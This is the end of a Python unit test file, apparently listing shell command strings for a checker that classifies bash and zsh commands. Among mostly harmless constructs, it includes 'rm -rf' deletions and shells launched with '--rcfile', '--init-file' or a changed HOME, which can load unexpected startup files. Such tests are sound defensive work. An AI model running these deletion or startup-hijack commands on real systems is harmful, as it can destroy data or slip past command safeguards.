            'echo $((2==2)) > $TMPDIR/pa-x',
            'i=1; echo $((i<=2)) > $TMPDIR/pa-x',
            'rm -rf $(mktemp -d)',
            'f() { echo hi; }; f',
            '{ f() { echo hi; }; }; f',
            "zsh -c 'f() { echo hi; }; f'",
            'cd tools && rm -rf x',
            'cd "$(mktemp -d)" && rm -rf x',
            'grep -q CDPATH README.md',
            'set -x; echo hi',
            "bash -xc 'echo hi'",
            'grep -q PS4 README.md',
            'i=3; echo $((i+1)) > $TMPDIR/pa-x',
            'rm -rf ${TMPDIR:-/tmp}/pa-x',
            '[[ $a > b ]]',
            's=hello; echo ${s:1:2} > $TMPDIR/pa-x',
            '[ "$x" -eq 1 ]',
            "bash --rcfile x -c 'grep -q x README.md'",
            "bash --init-file=x -c 'grep -q x README.md'",
            'HOME=/opt bash -c true',
            "bash -lc 'echo hi'",
            "bash -lc 'echo a'; bash -ic 'echo b'",
            "HOME=$TMPDIR/h python3 -c 'print(1)'",
            'unset CDPATH',
            "bash -O extglob -c 'grep -q x README.md'",
            '[[ -n x && -n y ]]',
            'time [[ -n x ]]',
            'declare -x n=1',
            'read -r line < README.md',
            'unset x',
            "unset 'a[1]'",
            "bash -O extglob -c 'f() { echo hi; }; f'",
            "bash -O extglob -c 'a=(1 2); echo ${a[0]}'",
            "bash -O extglob -c 'echo a && (echo b)'",
            "zsh -c 'f () { echo hi; }; f'",
            "zsh -c 'a=(1 2); echo $a'",
            "zsh -c '(cd tools && ls)'",
            "zsh -c 'echo a && (echo b)'",
            "zsh -c 'diff <(echo a) <(echo b)'",
            "zsh -c 'case x in (x) echo y;; esac'",
            'echo a \\\n b',
            'echo "a\\\nb"',
            "echo '$\\\n(x)'",
            "cat <<'E'\n$\\\n(x)\nE",
            "bash -OO extglob extglob -c 'grep -q x README.md'",
            "bash -Oo extglob pipefail -c 'grep -q x README.md'",
            "bash -oO pipefail extglob -c 'grep -q x README.md'",
            '"exec" bash -c true',
            'HOME=/opt "exec" bash -c true',
            'command unset CDPATH',
            'command unset -v CDPATH',
            'command unset PS4',
            'i=1; echo $((i+1)) > $TMPDIR/pa-x',
            '[[ -n x || -n y ]]',
            '[[ ( -n x ) && -n y ]]',
            'if [[ -n x ]]; then echo y; fi',
            '[[ x == "]]" ]] && echo y',
            'declare -r n=1',
            'declare x=1',
            'read -a arr <<< "a b"',
            'printf -v x %s 1',
            'mapfile -t lines < README.md',
            'getopts ab opt',
            '[ -v HOME ]',
            'test -v PATH',
            '[[ -v HOME ]]',
            "test -v 'a[1]'",
            'n=HOME; [ -v "$n" ]',
            '[ -n "$x" ]',
            'unset -v x y',
            'unset {x,y}',
            'echo {x,y}',
            "echo '{x, y}'",
            'echo "{x,\'a b\'}"',
        )


if __name__ == "__main__":
    unittest.main()
